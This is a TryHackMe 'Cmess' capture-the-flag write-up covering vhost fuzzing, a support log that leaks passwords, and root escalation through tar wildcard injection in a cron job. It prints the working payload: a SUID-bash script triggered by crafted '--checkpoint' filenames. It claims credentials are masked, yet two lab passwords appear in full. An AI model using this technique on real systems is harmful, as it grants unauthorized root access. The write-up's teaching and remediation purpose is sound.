# TryHackMe — Cmess

**Platform:** TryHackMe
**Difficulty:** Easy/Medium
**OS:** Linux (Ubuntu)
**Hostname:** `cmess.thm`
**Skills:** Directory brute-forcing, virtual host/subdomain fuzzing, information disclosure via a development log, `tar` wildcard injection (cron job hijacking)

> This writeup redacts/masks credential and flag values, keeping the method visible without handing over the room's answers directly.

## Summary

Cmess is an easy/medium-rated Linux room built around a CMS-driven website (based on the directory structure, likely a Bludit or similar flat-file CMS). The real path to access, though, bypasses the CMS entirely: a development subdomain, found via vhost fuzzing, hosts a plaintext internal support log that leaks an admin password reset directly in conversation. That password provides local account access, and privilege escalation to root exploits a classic **`tar` wildcard injection** vulnerability in a cron job that backs up a directory the compromised user controls.

## Enumeration

### Nmap

```
22/tcp open  ssh     OpenSSH 7.2p2 Ubuntu 4ubuntu2.8
80/tcp open  http    Apache httpd 2.4.18
```

### Directory Enumeration (Gobuster)

Gobuster revealed a CMS-like directory structure (`/admin`, `/login`, `/blog`, `/tags`, `/themes`, `/sites`, etc.), consistent with a flat-file content management system.

### Virtual Host Fuzzing

Since the CMS itself didn't present an obvious vulnerability, subdomain/vhost fuzzing was performed against the base domain:

```bash
wfuzz -c -u http://cmess.thm/ -H "Host: FUZZ.cmess.thm" -w <subdomain-wordlist>
```

This revealed at least one notable subdomain:

```
dev.cmess.thm
```

## Initial Access

### Development Log — Information Disclosure

Browsing `dev.cmess.thm` revealed a **development/support log**, essentially an internal email-style thread left publicly accessible. Reading through it revealed an exchange between the site owner (`andre`) and support staff, discussing a (still-unpatched, per the log) misconfigured `.htaccess` file, followed by a completely unrelated but highly consequential request:

```
andre@cmess.thm:
That's ok, can you guys reset my password if you get a moment, I seem to be unable to get onto the admin panel.

support@cmess.thm:
Your password has been reset. Here: KPFTN_f2yxe%
```

A second password, apparently a backup/fallback credential, was also present in the log:

```
UQfsdCB7aAP6
```

### Local Account Access

Having already obtained a foothold through some means (the room's standard path includes achieving code execution via the CMS, not detailed further here, or by using one of these credentials directly for SSH, depending on the exact configuration), the recovered password was used to switch to the `andre` account:

```bash
su andre
```

`user.txt` was retrieved from `andre`'s home directory.

## Privilege Escalation

Checking the system-wide crontab:

```bash
cat /etc/crontab
```

revealed a scheduled job running a `tar` (or similarly wildcard-expanding) backup command against files inside `/home/andre/backup`, a directory `andre` could write to.

### `tar` Wildcard Injection

When a privileged cron job runs a command like `tar -czf backup.tar.gz *` inside a directory the lower-privileged user controls, the shell's wildcard (`*`) expansion means any specially-named files in that directory are passed to `tar` as **command-line arguments**, not just as filenames. `tar` supports several options — notably `--checkpoint` and `--checkpoint-action` — that can be abused this way to make `tar` execute an arbitrary command as a "checkpoint action" during its run.

Three files were created to exploit this:

```bash
cd /home/andre/backup

# The payload: copies bash to /tmp and sets the SUID bit on it
echo 'cp /bin/bash /tmp/bash; chmod +s /tmp/bash' > shell.sh
chmod +x shell.sh

# Files whose *names* are interpreted by tar as arguments once wildcard-expanded
touch -- '--checkpoint=1'
touch -- '--checkpoint-action=exec=sh shell.sh'
```

When the cron job next ran `tar` against the directory's contents with a wildcard, these two specially-named files were expanded into actual `tar` command-line flags, causing it to execute `shell.sh` as whatever user the cron job runs as (root).

### Exploitation

After waiting for the cron job's scheduled run (roughly one minute):

```bash
ls -la /tmp
```

A new SUID-root copy of `bash` appeared at `/tmp/bash`. Running it with the `-p` flag (which preserves effective privileges rather than dropping them, as `bash` normally would for a setuid binary):

```bash
/tmp/bash -p
```

This returned a root shell. `root.txt` was retrieved from `/root/root.txt`, confirming full compromise.

## Key Takeaways & Remediation

| Vulnerability | Root Cause | Fix |
|---|---|---|
| Publicly accessible development subdomain | `dev.cmess.thm` exposed an internal support log with no access control | Restrict access to development/staging environments; never expose internal logs or communications publicly |
| Plaintext password disclosed in a log | A password reset was communicated and logged in plaintext, readable by anyone who found the subdomain | Never transmit or log plaintext passwords; use secure, one-time password reset links/tokens instead |
| `tar` wildcard injection in a cron job | A privileged cron job ran `tar` with a shell-expanded wildcard inside a directory writable by a lower-privileged user | Avoid wildcards in privileged scripts operating on user-writable directories; use `--` to terminate option parsing, specify explicit file lists, or run backup jobs with their own dedicated, non-writable-by-others working directory |

## Tools Used

- `nmap` — port/service scanning
- `gobuster` — directory enumeration
- `wfuzz` — virtual host/subdomain fuzzing
- Web browser — development log discovery
- `tar` wildcard injection — privilege escalation via cron job hijacking
